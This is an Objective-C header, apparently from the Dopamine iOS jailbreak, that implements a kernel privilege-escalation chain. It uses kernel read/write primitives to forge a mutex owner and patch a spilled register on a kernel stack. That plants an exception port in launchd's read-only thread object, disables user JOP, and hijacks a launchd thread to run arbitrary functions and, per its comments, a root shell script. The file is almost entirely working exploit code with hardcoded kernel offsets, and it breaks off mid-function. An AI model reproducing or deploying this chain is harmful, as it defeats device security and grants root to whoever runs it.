//
//  DOTerminusRemoteCall.h
//  Dopamine
//
//  Writable-only elevation for iOS 27 (24B5110a / iPhone17,5).
//
//  Goal: get code execution with launchd's credentials (root, unsandboxed,
//  platform) without writing any read-only credential zone.  No ucred, proc_ro,
//  sandbox label or code-sign flag is changed.
//
//  Mechanism (TaskRop-style remote call, writable kernel memory only):
//   1. Trojan install: a suspended syscall thread is pointed at
//      thread_set_exception_ports() with a suspended dummy thread.  The dummy
//      thread's mutex looks owned by this thread, so the kernel blocks inside
//      thread_set_exception_ports_internal() after it fetched the dummy's
//      thread_ro into x27.  The x27 spill on the call thread's kernel stack is
//      overwritten with the target thread_ro.  Releasing the mutex lets the
//      kernel install our exception port into the target thread_ro itself.
//   2. Entry: pc, lr, cpsr, x16 and x17 of a saved user state are covered by
//      the kernel jophash (ml_check_signed_state panics on a raw write:
//      "JOP Hash Mismatch Detected").  sp and fp are not hashed.  The blocked
//      thread (in mach_msg) gets sp = 0x40 (unmapped first page); after the
//      wake its first stack use faults with BAD_ACCESS on our exception port.
//      The reply carries the full new state (pc = getpid, lr = 0x401,
//      sp = original); the kernel signs that state itself.  The thread then
//      faults at 0x401 with x0 = getpid().
//   3. Every following call answers the pending fault with new registers
//      (pc = function, lr = 0x401, x0..x7 = args, x19..x28 = data).  The
//      thread runs the function and faults at 0x401 again.
//   4. setjmp(env) is used as an 80-byte write primitive (it stores x19..x28 raw
//      at env+0..0x47) to plant strings and argv in the target.
//   5. posix_spawn("/bin/sh", "-c", script) runs in launchd's context and
//      writes a root proof file into this app's Documents directory.
//
//  24B5110a layout, measured from the kernel and the v2 diagnostics:
//   - task.threads queue head at task+0x50, thread link next at thread+0x408
//   - thread.t_tro at 0x418; tro.owner at 0x0, tro.task at 0x28,
//     tro.tro_exc_actions at 0x30
//   - thread.machine flags at 0x100 (bit 0 = DISABLE_USER_JOP); thread.options
//     (TH_IN_MACH_EXCEPTION = 0x8000) at 0xc8; saved user state pointer at
//     0x108 (plain) and 0x110 (signed); kstackptr at 0x150; thread.mutex data
//     at 0x440; ctid at 0x4f0
//   - arm_saved_state64: flavor 0x15 at 0x0, x0 at 0x8, lr at 0xf8, sp at 0x100,
//     pc at 0x108, cpsr at 0x110, jophash at 0x128, size 0x130; the jophash
//     covers pc, cpsr, lr, x16, x17 with the state address as diversifier
//   - thread_set_exception_ports_internal returns after lck_mtx_lock_slow at
//     live static 0xfffffff00ac3f838 (the local kinner.macho build is 0x8000
//     lower); lck_mtx_lock_slow spills its x27 at fp-0x48

#ifndef DOTERMINUS_REMOTE_CALL_H
#define DOTERMINUS_REMOTE_CALL_H

#import <mach/bootstrap.h>
#import <crt_externs.h>
#import <pthread.h>

extern kern_return_t bootstrap_look_up(mach_port_t bp, const char *service_name, mach_port_t *sp);

#define TRC_TASK_THREADS_OFF          0x50
#define TRC_THREAD_CHAIN_OFF          0x408
#define TRC_THREAD_T_TRO_OFF          0x418
#define TRC_THREAD_MACHINE_FLAGS      0x100
#define TRC_THREAD_OPTIONS_OFF        0xc8
#define TRC_THREAD_SAVED_STATE_CTX    0x108
#define TRC_THREAD_SAVED_STATE_UP     0x110
#define TRC_THREAD_KSTACKPTR_OFF      0x150
#define TRC_THREAD_CPU_DATA_OFF       0x1b8
#define TRC_THREAD_MUTEX_DATA_OFF     0x440
#define TRC_THREAD_CTID_OFF           0x4f0
#define TRC_TRO_TASK_OFF              0x28
#define TRC_TRO_EXC_ACTIONS_OFF       0x30
#define TRC_LR_AFTER_MTX_LOCK         0xfffffff00ac3f838ULL
#define TRC_MTX_X27_SPILL_FROM_FP     (-0x48)
#define TRC_TH_IN_MACH_EXCEPTION      0x8000
#define TRC_DISABLE_USER_JOP          0x1
#define TRC_EA_STRIDE                 0x20
#define TRC_FAKE_LR                   0x401ULL
#define TRC_EXC_BAD_ACCESS_TYPE       1
#define TRC_EXC_BEHAVIOR              (EXCEPTION_STATE | MACH_EXCEPTION_CODES)
#define TRC_INSTALL_MASK              (EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS)
#define TRC_LOCK_RELEASE              0x40000000U
#define TRC_MACH_MSG2_TRAP_X16        0xffffffffffffffd1ULL
#define TRC_MACH_MSG_TRAP_X16         0xffffffffffffffe1ULL
#define TRC_SPILL_BYTES               80
#define TRC_SPILL_STRIDE              0x50

#ifndef MPO_PROVISIONAL_ID_PROT_OPTOUT
#define MPO_PROVISIONAL_ID_PROT_OPTOUT 0x8000
#endif

extern int pthread_create_suspended_np(pthread_t * __restrict,
    const pthread_attr_t * __restrict, void *(*)(void *), void *);
extern mach_port_t pthread_mach_thread_np(pthread_t);

typedef struct {
    mach_msg_header_t head;
    uint64_t ndr;
    uint32_t exception;
    uint32_t codeCnt;
    uint64_t codeFirst;
    uint64_t codeSecond;
    uint32_t flavor;
    uint32_t oldStateCnt;
    TerminusThreadState state;
    uint64_t padding[2];
} TerminusExceptionMessage;

typedef struct __attribute__((packed)) {
    mach_msg_header_t head;
    uint64_t ndr;
    uint32_t retCode;
    uint32_t flavor;
    uint32_t newStateCnt;
    TerminusThreadState state;
} TerminusExceptionReply;

_Static_assert(sizeof(TerminusThreadState) == 0x110,
               "TerminusThreadState size");
_Static_assert(offsetof(TerminusExceptionMessage, state) == 0x40 &&
               sizeof(TerminusExceptionMessage) == 0x160,
               "TerminusExceptionMessage layout");
_Static_assert(sizeof(TerminusExceptionReply) == 0x13c,
               "TerminusExceptionReply layout");

typedef void (^TerminusRCWakeBlock)(void);

typedef struct {
    mach_port_t exPort;
    uint64_t thread;
    uint64_t tro;
    uint64_t task;
    uint64_t stateAddr;
    TerminusSavedState64 original;
    BOOL haveOriginal;
    TerminusExceptionMessage pending;
    BOOL havePending;
    uint64_t jopOrigQword;
    BOOL jopChanged;
    BOOL actionsInstalled;
    int callCount;
} TerminusRCSession;

static volatile int gTerminusRCTestStop = 0;
static mach_port_t gTerminusRCTestPort = MACH_PORT_NULL;
static volatile int gTerminusRCWakeStop = 0;
static int gTerminusRCUnsafe = 0;

static uint64_t TerminusRCUnpac(uint64_t v)
{
    if (!v) return 0;
    return (v & 0x7FFFFFFFFFULL) | 0xFFFFFF8000000000ULL;
}

static BOOL TerminusRCPtrOK(uint64_t v)
{
    if (!v || (v >> 48) != 0xffff) return NO;
    uint64_t top = v >> 32;
    return top >= 0xffffffc0 && top <= 0xfffffff0;
}

static BOOL TerminusRCRead(uint64_t va, void *out, size_t len)
{
    if (!va || !out || len == 0) return NO;
    if (!TerminusRCPtrOK(va) || !TerminusRCPtrOK(va + len - 1)) return NO;
    return kreadbuf(va, out, len) == 0;
}

static uint64_t TerminusRCRead64(uint64_t va)
{
    uint64_t v = 0;
    return TerminusRCRead(va, &v, 8) ? v : 0;
}

static uint32_t TerminusRCRead32(uint64_t va)
{
    uint32_t v = 0;
    return TerminusRCRead(va, &v, 4) ? v : 0;
}

static mach_port_t TerminusRCCreateExceptionPort(void)
{
    mach_port_options_t options = {
        .flags = MPO_INSERT_SEND_RIGHT | MPO_PROVISIONAL_ID_PROT_OPTOUT,
        .mpl = { .mpl_qlimit = 0 }
    };
    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = mach_port_construct(mach_task_self(), &options, 0, &port);
    if (kr != KERN_SUCCESS) {
        TerminusProgress([NSString stringWithFormat:@"APP rc exPort construct failed kr=0x%x", kr]);
        return MACH_PORT_NULL;
    }
    return port;
}

static BOOL TerminusRCWaitException(mach_port_t port, TerminusExceptionMessage *exc, int timeoutMs)
{
    memset(exc, 0, sizeof(*exc));
    kern_return_t kr = mach_msg(&exc->head, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
        (mach_msg_size_t)sizeof(*exc), port, (mach_msg_timeout_t)timeoutMs, MACH_PORT_NULL);
    return kr == KERN_SUCCESS;
}

static void TerminusRCReplyRaw(TerminusExceptionMessage *exc, TerminusThreadState *state)
{
    uint8_t replyBuf[sizeof(TerminusExceptionReply)];
    memset(replyBuf, 0, sizeof(replyBuf));
    TerminusExceptionReply *reply = (TerminusExceptionReply *)replyBuf;
    reply->head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MOVE_SEND_ONCE, 0);
    reply->head.msgh_size = (mach_msg_size_t)sizeof(replyBuf);
    reply->head.msgh_remote_port = exc->head.msgh_remote_port;
    reply->head.msgh_local_port = MACH_PORT_NULL;
    reply->head.msgh_id = exc->head.msgh_id + 100;
    reply->ndr = exc->ndr;
    reply->retCode = 0;
    reply->flavor = ARM_THREAD_STATE64;
    reply->newStateCnt = ARM_THREAD_STATE64_COUNT;
    memcpy(&reply->state, state, sizeof(*state));
    kern_return_t kr = mach_msg(&reply->head, MACH_SEND_MSG,
        (mach_msg_size_t)sizeof(replyBuf), 0, MACH_PORT_NULL,
        MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) {
        TerminusProgress([NSString stringWithFormat:@"APP rc reply failed kr=0x%x", kr]);
    }
}

static TerminusThreadState TerminusRCThreadStateFromSaved(const TerminusSavedState64 *saved)
{
    TerminusThreadState st;
    memset(&st, 0, sizeof(st));
    memcpy(st.x, saved->x, sizeof(st.x));
    st.fp = saved->fp;
    st.lr = saved->lr;
    st.sp = saved->sp;
    st.pc = saved->pc;
    st.cpsr = saved->cpsr;
    st.flags = saved->trailing;
    return st;
}

static uint64_t TerminusRCTroOf(uint64_t thread)
{
    if (!TerminusRCPtrOK(thread)) return 0;
    uint64_t raw = TerminusRCRead64(thread + TRC_THREAD_T_TRO_OFF);
    uint64_t cands[2] = { raw, TerminusRCUnpac(raw) };
    for (int i = 0; i < 2; i++) {
        uint64_t tro = cands[i];
        if (!TerminusRCPtrOK(tro)) continue;
        if (TerminusRCRead64(tro) == thread) return tro;
    }
    return 0;
}

static uint64_t TerminusRCThreadByPort(mach_port_t port)
{
    uint64_t thr = task_get_ipc_port_kobject(task_self(), port);
    return TerminusRCTroOf(thr) ? thr : 0;
}

static int TerminusRCTaskThreads(uint64_t task, uint64_t *out, int max)
{
    if (!TerminusRCPtrOK(task) || max <= 0) return 0;
    uint64_t head = task + TRC_TASK_THREADS_OFF;
    uint64_t cur = TerminusRCRead64(head);
    int count = 0;
    for (int i = 0; i < max + 16 && cur && cur != head; i++) {
        if (!TerminusRCPtrOK(cur)) {
            uint64_t unp = TerminusRCUnpac(cur);
            if (!TerminusRCPtrOK(unp)) break;
            cur = unp;
        }
        uint64_t tro = TerminusRCTroOf(cur);
        if (tro && TerminusRCRead64(tro + TRC_TRO_TASK_OFF) == task) {
            if (count < max) out[count++] = cur;
        }
        uint64_t next = TerminusRCRead64(cur + TRC_THREAD_CHAIN_OFF);
        if (!TerminusRCPtrOK(next)) next = TerminusRCUnpac(next);
        if (!next || next == cur) break;
        cur = next;
    }
    return count;
}

static BOOL TerminusRCDisableUserJop(uint64_t thread, uint64_t *origQwordOut)
{
    if (!TerminusRCPtrOK(thread)) return NO;
    uint64_t q = TerminusRCRead64(thread + TRC_THREAD_MACHINE_FLAGS);
    if (origQwordOut) *origQwordOut = q;
    uint32_t flags = (uint32_t)q;
    TerminusProgress([NSString stringWithFormat:
        @"APP rc jop thread=0x%llx flags=0x%llx", thread, q]);
    if (flags & TRC_DISABLE_USER_JOP) return YES;
    uint64_t desired = (1ULL << 32) | (uint64_t)(flags | TRC_DISABLE_USER_JOP);
    int r = krw_kmax64(thread + TRC_THREAD_MACHINE_FLAGS, desired);
    uint64_t q2 = TerminusRCRead64(thread + TRC_THREAD_MACHINE_FLAGS);
    BOOL ok = (r == 0) && (((uint32_t)q2) & TRC_DISABLE_USER_JOP);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc jop kmax r=%d now=0x%llx ok=%d", r, q2, ok]);
    return ok;
}

static BOOL TerminusRCClearInMachException(uint64_t thread)
{
    if (!TerminusRCPtrOK(thread)) return NO;
    uint64_t q = TerminusRCRead64(thread + TRC_THREAD_OPTIONS_OFF);
    if (!(q & TRC_TH_IN_MACH_EXCEPTION)) return YES;
    uint32_t desired = (uint32_t)(q & 0xffffULL) & ~(uint32_t)TRC_TH_IN_MACH_EXCEPTION;
    int r0 = krw_kzero64(thread + TRC_THREAD_OPTIONS_OFF);
    uint64_t q1 = 0;
    BOOL read1 = TerminusRCRead(thread + TRC_THREAD_OPTIONS_OFF, &q1, 8);
    if (r0 != 0 || !read1 || (q1 & TRC_TH_IN_MACH_EXCEPTION)) {
        TerminusProgress([NSString stringWithFormat:
            @"APP rc clear: zero not exact q=0x%llx r=%d now=0x%llx", q, r0, q1]);
        int re = krw_kwrite64_exact(thread + TRC_THREAD_OPTIONS_OFF, 0);
        q1 = 0;
        read1 = TerminusRCRead(thread + TRC_THREAD_OPTIONS_OFF, &q1, 8);
        if (re != 0 || !read1 || (q1 & TRC_TH_IN_MACH_EXCEPTION)) {
            TerminusProgress([NSString stringWithFormat:
                @"APP rc clear FAILED q=0x%llx r=%d now=0x%llx", q, re, q1]);
            return NO;
        }
    }
    BOOL ok = YES;
    if (desired) {
        int r1 = krw_kmax64(thread + TRC_THREAD_OPTIONS_OFF, (1ULL << 32) | desired);
        uint64_t q2 = 0;
        BOOL read2 = TerminusRCRead(thread + TRC_THREAD_OPTIONS_OFF, &q2, 8);
        ok = (r1 == 0) && read2 && !(q2 & TRC_TH_IN_MACH_EXCEPTION);
    }
    return ok;
}

static BOOL TerminusRCSavedStateRead(uint64_t thread, uint64_t *stateAddrOut,
                                     TerminusSavedState64 *out, NSString **detail)
{
    if (!TerminusRCPtrOK(thread)) {
        if (detail) *detail = @"bad thread";
        return NO;
    }
    uint64_t ctx = TerminusRCRead64(thread + TRC_THREAD_SAVED_STATE_CTX);
    uint64_t raw = TerminusRCRead64(thread + TRC_THREAD_SAVED_STATE_UP);
    uint64_t cands[3] = { ctx, TerminusRCUnpac(raw), raw };
    for (int i = 0; i < 3; i++) {
        uint64_t addr = cands[i];
        if (!TerminusRCPtrOK(addr) || (addr & 7)) continue;
        TerminusSavedState64 st;
        memset(&st, 0, sizeof(st));
        if (!TerminusRCRead(addr, &st, sizeof(st))) continue;
        if ((st.flavor & 0xffff) != 0x15) continue;
        if (st.pc == 0 || (st.pc >> 40) != 0) continue;
        if (stateAddrOut) *stateAddrOut = addr;
        if (out) *out = st;
        return YES;
    }
    if (detail) {
        *detail = [NSString stringWithFormat:
            @"state read failed ctx=0x%llx raw=0x%llx unp=0x%llx",
            ctx, raw, TerminusRCUnpac(raw)];
    }
    return NO;
}

static BOOL TerminusRCSavedStateWrite64(uint64_t stateAddr, uint64_t off, uint64_t value)
{
    uint64_t cur = 0;
    if (TerminusRCRead(stateAddr + off, &cur, 8) && cur == value) return YES;
    int r = krw_kwritebuf(stateAddr + off, &value, 8);
    uint64_t back = 0;
    BOOL ok = (r == 0) && TerminusRCRead(stateAddr + off, &back, 8) && back == value;
    TerminusProgress([NSString stringWithFormat:
        @"APP rc state write off=0x%llx val=0x%llx r=%d back=0x%llx ok=%d",
        off, value, r, back, ok]);
    return ok;
}

static uint64_t TerminusRCStackSavedState(uint64_t thread)
{
    if (!TerminusRCPtrOK(thread)) return 0;
    uint64_t raw = 0;
    for (int i = 0; i < 80; i++) {
        raw = TerminusRCRead64(thread + TRC_THREAD_KSTACKPTR_OFF);
        if (raw) break;
        usleep(25000);
    }
    uint64_t unp = TerminusRCUnpac(raw);
    if (!unp || (unp & 7)) return 0;
    if (!TerminusRCPtrOK(unp) || !TerminusRCPtrOK(unp + 0x100)) return 0;
    return unp;
}

static BOOL TerminusRCLooksLikeLr(uint64_t v, uint64_t wantLr)
{
    if (!v) return NO;
    if (v == wantLr) return YES;
    return TerminusRCUnpac(v) == wantLr;
}

// YES when addr is a kernel text address right after a BL or BLR.
static BOOL TerminusRCIsCallReturn(uint64_t addr)
{
    if (!TerminusRCPtrOK(addr) || (addr & 3)) return NO;
    uint32_t insn = 0;
    if (!TerminusRCRead(addr - 4, &insn, 4)) return NO;
    if ((insn & 0xFC000000U) == 0x94000000U) return YES; // bl
    if ((insn & 0xFFFFFC1FU) == 0xD63F0000U) return YES; // blr
    return NO;
}

// Find the saved x27 (the dummy thread_ro fetched by
// thread_set_exception_ports_internal before it blocked on the mutex) on the
// call thread's kernel stack.  The first pass walks the frame pointer chain
// from the saved kernel state; the second pass (deep, once) scans the stack
// for lck_mtx_lock_slow's saved return address or for the dummy thread_ro and
// cross-checks each hit against the other value.
static uint64_t TerminusRCFindSpilledTro(uint64_t kstack, uint64_t dummyTro, BOOL deep)
{
    uint64_t fp = TerminusRCRead64(kstack + 0x50);
    uint64_t sp = TerminusRCRead64(kstack + 0x60);
    uint64_t savedLr = TerminusRCRead64(kstack + 0x58);
    uint64_t slide = gSystemInfo.kernelConstant.slide;
    uint64_t wantLr = TRC_LR_AFTER_MTX_LOCK + slide;
    TerminusProgress([NSString stringWithFormat:
        @"APP rc install fp=0x%llx lr=0x%llx sp=0x%llx wantLr=0x%llx",
        fp, savedLr, sp, wantLr]);
    for (int i = 0; i < 32; i++) {
        if (!TerminusRCPtrOK(fp) || fp <= sp || fp >= kstack) {
            TerminusProgress([NSString stringWithFormat:
                @"APP rc walk stop i=%d fp=0x%llx ok=%d sp=0x%llx ks=0x%llx",
                i, fp, TerminusRCPtrOK(fp), sp, kstack]);
            break;
        }
        uint64_t rawLr = TerminusRCRead64(fp + 8);
        uint64_t lr = TerminusRCPtrOK(rawLr) ? rawLr : TerminusRCUnpac(rawLr);
        uint64_t prevRaw = TerminusRCRead64(fp);
        uint64_t prev = TerminusRCPtrOK(prevRaw) ? prevRaw : TerminusRCUnpac(prevRaw);
        if (i < 8) {
            TerminusProgress([NSString stringWithFormat:
                @"APP rc walk i=%d fp=0x%llx raw=0x%llx lr=0x%llx prev=0x%llx",
                i, fp, rawLr, lr, prev]);
        }
        if (TerminusRCLooksLikeLr(rawLr, wantLr)) {
            TerminusProgress([NSString stringWithFormat:
                @"APP rc walk frame=%d fp=0x%llx slot=0x%llx", i, fp,
                fp + TRC_MTX_X27_SPILL_FROM_FP]);
            return fp + TRC_MTX_X27_SPILL_FROM_FP;
        }
        uint64_t spill = TerminusRCRead64(fp + TRC_MTX_X27_SPILL_FROM_FP);
        if (spill == dummyTro) {
            TerminusProgress([NSString stringWithFormat:
                @"APP rc walk tro frame=%d fp=0x%llx slot=0x%llx", i, fp,
                fp + TRC_MTX_X27_SPILL_FROM_FP]);
            return fp + TRC_MTX_X27_SPILL_FROM_FP;
        }
        if (prev == fp) break;
        fp = prev;
    }
    if (!deep || !TerminusRCPtrOK(sp) || sp >= kstack) return 0;

    uint64_t lo = sp & ~0xFULL;
    uint64_t hi = kstack & ~0xFULL;
    uint64_t scan = 0, lrHits = 0, troHits = 0;
    for (uint64_t w = lo; w < hi; w += 16) {
        uint64_t buf[2] = {0, 0};
        scan++;
        if (!TerminusRCRead(w, buf, 16)) {
            TerminusProgress([NSString stringWithFormat:@"APP rc scan read fail 0x%llx", w]);
            break;
        }
        for (int j = 0; j < 2; j++) {
            uint64_t v = buf[j];
            uint64_t a = w + (uint64_t)j * 8;
            if (TerminusRCLooksLikeLr(v, wantLr)) {
                lrHits++;
                uint64_t slot = a - 0x50;
                uint64_t val = slot ? TerminusRCRead64(slot) : 0;
                TerminusProgress([NSString stringWithFormat:
                    @"APP rc scan lr hit at=0x%llx slot=0x%llx val=0x%llx", a, slot, val]);
                if (val == dummyTro) return slot;
            }
            if (v == dummyTro) {
                troHits++;
                uint64_t fpCand = a + 0x48;
                uint64_t lrRawCand = TerminusRCRead64(fpCand + 8);
                uint64_t lrCand = TerminusRCUnpac(lrRawCand);
                BOOL inRange = fpCand > sp && fpCand < kstack;
                BOOL match = inRange && TerminusRCLooksLikeLr(lrRawCand, wantLr);
                BOOL callRet = inRange && TerminusRCIsCallReturn(lrCand);
                TerminusProgress([NSString stringWithFormat:
                    @"APP rc scan tro hit at=0x%llx fp=0x%llx lr=0x%llx match=%d callret=%d",
                    a, fpCand, lrCand, match, callRet]);
                if (match || callRet) return a;
            }
        }
    }
    TerminusProgress([NSString stringWithFormat:
        @"APP rc scan done windows=%llu lrHits=%llu troHits=%llu", scan, lrHits, troHits]);
    return 0;
}

static BOOL TerminusRCPatchSlot(uint64_t slot, uint64_t dummyTro, uint64_t targetTro)
{
    TerminusProgress([NSString stringWithFormat:
        @"APP rc install patch slot=0x%llx old=0x%llx new=0x%llx", slot, dummyTro, targetTro]);
    int c = krw_kmax64(slot, dummyTro - 1);
    if (c != 0) {
        TerminusProgress([NSString stringWithFormat:@"APP rc install canary r=%d", c]);
        return NO;
    }
    int r;
    if (targetTro > dummyTro) {
        r = krw_kmax64(slot, targetTro);
    } else {
        r = krw_kwrite64_exact(slot, targetTro);
    }
    uint64_t back = TerminusRCRead64(slot);
    BOOL ok = (r == 0) && (back == targetTro);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc install patch r=%d back=0x%llx ok=%d", r, back, ok]);
    return ok;
}

// Trojan install: the kernel writes our exception port into the target
// thread_ro through its own zalloc_ro path.  Only writable memory is touched:
// the dummy thread's mutex word, the call thread's kernel stack and the target
// thread_ro's actions pointer.
static BOOL TerminusRCInstallActions(uint64_t targetThread, uint64_t targetTro, mach_port_t exPort)
{
    if (gTerminusRCUnsafe) {
        TerminusProgress(@"APP rc install refused: unsafe state");
        return NO;
    }
    uint64_t dummyFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getpid");
    uint64_t callFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "thread_set_exception_ports");
    if (!dummyFn || !callFn) {
        TerminusProgress(@"APP rc install dlsym failed");
        return NO;
    }
    pthread_t dummyPt = NULL;
    if (pthread_create_suspended_np(&dummyPt, NULL, (void *(*)(void *))dummyFn, NULL) != 0) {
        TerminusProgress(@"APP rc install dummy pthread failed");
        return NO;
    }
    mach_port_t dummyPort = pthread_mach_thread_np(dummyPt);
    uint64_t dummyThread = TerminusRCThreadByPort(dummyPort);
    if (!dummyThread) {
        TerminusProgress(@"APP rc install dummy thread resolve failed");
        return NO;
    }
    uint64_t dummyTro = TerminusRCTroOf(dummyThread);
    mach_port_t selfPort = mach_thread_self();
    uint64_t selfThread = TerminusRCThreadByPort(selfPort);
    if (selfPort != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), selfPort);
    uint32_t ownerCtid = selfThread ? TerminusRCRead32(selfThread + TRC_THREAD_CTID_OFF) : 0;
    uint64_t mutexQword = TerminusRCRead64(dummyThread + TRC_THREAD_MUTEX_DATA_OFF);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc install dummy=0x%llx tro=0x%llx self=0x%llx ctid=%u mutex=0x%llx",
        dummyThread, dummyTro, selfThread, ownerCtid, mutexQword]);
    if (!dummyTro || !ownerCtid || ownerCtid >= TRC_LOCK_RELEASE || mutexQword != 0) {
        TerminusProgress(@"APP rc install dummy state not usable");
        return NO;
    }

    usleep(250000);

    pthread_t callPt = NULL;
    if (pthread_create_suspended_np(&callPt, NULL, (void *(*)(void *))0x1, NULL) != 0) {
        TerminusProgress(@"APP rc install call pthread failed");
        return NO;
    }
    mach_port_t callPort = pthread_mach_thread_np(callPt);
    uint64_t callThread = TerminusRCThreadByPort(callPort);
    if (!callThread) {
        TerminusProgress(@"APP rc install call thread resolve failed");
        return NO;
    }
    TerminusProgress([NSString stringWithFormat:@"APP rc install call=0x%llx", callThread]);
    usleep(250000);

    int mr = krw_kmax64(dummyThread + TRC_THREAD_MUTEX_DATA_OFF, (uint64_t)ownerCtid);
    uint32_t mutexNow = TerminusRCRead32(dummyThread + TRC_THREAD_MUTEX_DATA_OFF);
    TerminusProgress([NSString stringWithFormat:@"APP rc install block write r=%d mutex=0x%x", mr, mutexNow]);
    if (mr != 0 || mutexNow != ownerCtid) return NO;

    mach_port_t callMon = TerminusRCCreateExceptionPort();
    kern_return_t setKr = thread_set_exception_ports(callPort,
        EXC_MASK_BAD_ACCESS | EXC_MASK_BAD_INSTRUCTION | EXC_MASK_BREAKPOINT,
        callMon, TRC_EXC_BEHAVIOR, ARM_THREAD_STATE64);
    kern_return_t resKr = thread_resume(callPort);
    TerminusExceptionMessage bootExc;
    BOOL gotFault = (callMon != MACH_PORT_NULL) &&
        TerminusRCWaitException(callMon, &bootExc, 5000);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc install boot set=0x%x resume=0x%x fault=%d pc=0x%llx sp=0x%llx",
        setKr, resKr, gotFault, gotFault ? bootExc.state.pc : 0,
        gotFault ? bootExc.state.sp : 0]);
    if (setKr != KERN_SUCCESS || resKr != KERN_SUCCESS || !gotFault) {
        uint64_t rel = TRC_LOCK_RELEASE;
        krw_kwritebuf(dummyThread + TRC_THREAD_MUTEX_DATA_OFF, &rel, 8);
        return NO;
    }
    TerminusThreadState st = bootExc.state;
    st.pc = callFn;
    st.lr = TRC_FAKE_LR;
    st.x[0] = dummyPort;
    st.x[1] = TRC_INSTALL_MASK;
    st.x[2] = exPort;
    st.x[3] = TRC_EXC_BEHAVIOR;
    st.x[4] = ARM_THREAD_STATE64;
    st.flags = 0;
    TerminusRCReplyRaw(&bootExc, &st);

    usleep(150000);
    TerminusExceptionMessage early;
    BOOL earlyFault = (callMon != MACH_PORT_NULL) &&
        TerminusRCWaitException(callMon, &early, 400);
    TerminusProgress([NSString stringWithFormat:@"APP rc install early_fault=%d", earlyFault]);

    uint64_t kstack = 0, slot = 0;
    BOOL needle = NO;
    BOOL deepDone = NO;
    for (int i = 0; i < 10 && !needle; i++) {
        if (i) usleep(200000);
        uint64_t ks = TerminusRCStackSavedState(callThread);
        if (!ks) {
            TerminusProgress([NSString stringWithFormat:@"APP rc install iter=%d no kstack", i]);
            continue;
        }
        kstack = ks;
        if (!slot) {
            slot = TerminusRCFindSpilledTro(ks, dummyTro, !deepDone);
            deepDone = YES;
        }
        uint64_t reg = TerminusRCRead64(ks + 0x40);
        uint64_t spilled = slot ? TerminusRCRead64(slot) : 0;
        TerminusProgress([NSString stringWithFormat:
            @"APP rc install iter=%d kstack=0x%llx x27=0x%llx slot=0x%llx spill=0x%llx",
            i, ks, reg, slot, spilled]);
        if (spilled == dummyTro) needle = YES;
        else if (reg == dummyTro) { slot = ks + 0x40; needle = YES; }
        else slot = 0;
    }
    BOOL patched = needle ? TerminusRCPatchSlot(slot, dummyTro, targetTro) : NO;
    TerminusProgress([NSString stringWithFormat:@"APP rc install patched=%d", patched]);
    if (!patched) {
        gTerminusRCUnsafe = 1;
        TerminusProgress(@"APP rc install abort: spill not found, call thread stays blocked");
        return NO;
    }

    uint64_t relQword = TerminusRCRead64(dummyThread + TRC_THREAD_MUTEX_DATA_OFF);
    relQword = (relQword & 0xffffffff00000000ULL) | TRC_LOCK_RELEASE;
    int rr = -1;
    uint64_t relNow = 0;
    for (int attempt = 0; attempt < 4; attempt++) {
        rr = krw_kwritebuf(dummyThread + TRC_THREAD_MUTEX_DATA_OFF, &relQword, 8);
        relNow = TerminusRCRead64(dummyThread + TRC_THREAD_MUTEX_DATA_OFF);
        if ((relNow & 0xffffffffULL) == TRC_LOCK_RELEASE) break;
        usleep(100000);
    }
    kern_return_t kick = KERN_FAILURE;
    if ((relNow & 0xffffffffULL) == TRC_LOCK_RELEASE) {
        kick = thread_set_exception_ports(dummyPort, 0, exPort,
            TRC_EXC_BEHAVIOR, ARM_THREAD_STATE64);
    } else {
        gTerminusRCUnsafe = 1;
    }
    TerminusProgress([NSString stringWithFormat:
        @"APP rc install release r=%d now=0x%llx kick=0x%x", rr, relNow, kick]);
    if (gTerminusRCUnsafe) return NO;

    usleep(700000);
    uint64_t actionsRaw = TerminusRCRead64(targetTro + TRC_TRO_EXC_ACTIONS_OFF);
    uint64_t actionsPtr = TerminusRCPtrOK(actionsRaw) ? actionsRaw : TerminusRCUnpac(actionsRaw);
    BOOL installed = TerminusRCPtrOK(actionsPtr);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc install actions=0x%llx installed=%d", actionsRaw, installed]);
    return installed;
}

static void TerminusRCRestoreJop(TerminusRCSession *s)
{
    if (!s || !s->jopChanged || !TerminusRCPtrOK(s->thread)) return;
    uint64_t cur = TerminusRCRead64(s->thread + TRC_THREAD_MACHINE_FLAGS);
    if ((uint32_t)cur == (uint32_t)s->jopOrigQword) {
        s->jopChanged = NO;
        return;
    }
    int r;
    if (s->jopOrigQword == 0) {
        r = krw_kzero64(s->thread + TRC_THREAD_MACHINE_FLAGS);
    } else {
        r = krw_kwrite64_exact(s->thread + TRC_THREAD_MACHINE_FLAGS, s->jopOrigQword);
    }
    uint64_t back = TerminusRCRead64(s->thread + TRC_THREAD_MACHINE_FLAGS);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc jop restore r=%d now=0x%llx want=0x%llx", r, back, s->jopOrigQword]);
    s->jopChanged = NO;
}

static void TerminusRCSendEmptyMessage(mach_port_t port, mach_msg_id_t msgid)
{
    uint8_t msg[0x20];
    memset(msg, 0, sizeof(msg));
    mach_msg_header_t *hdr = (mach_msg_header_t *)msg;
    hdr->msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    hdr->msgh_size = (mach_msg_size_t)sizeof(msg);
    hdr->msgh_remote_port = port;
    hdr->msgh_local_port = MACH_PORT_NULL;
    hdr->msgh_id = msgid;
    mach_msg(hdr, MACH_SEND_MSG, (mach_msg_size_t)sizeof(msg), 0, MACH_PORT_NULL,
             MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
}

static void TerminusRCSessionStop(TerminusRCSession *s)
{
    if (!s || !s->exPort || !s->haveOriginal) return;
    if (!s->havePending) {
        if (!TerminusRCWaitException(s->exPort, &s->pending, 3000)) {
            TerminusProgress(@"APP rc stop: no pending exception");
            return;
        }
        s->havePending = YES;
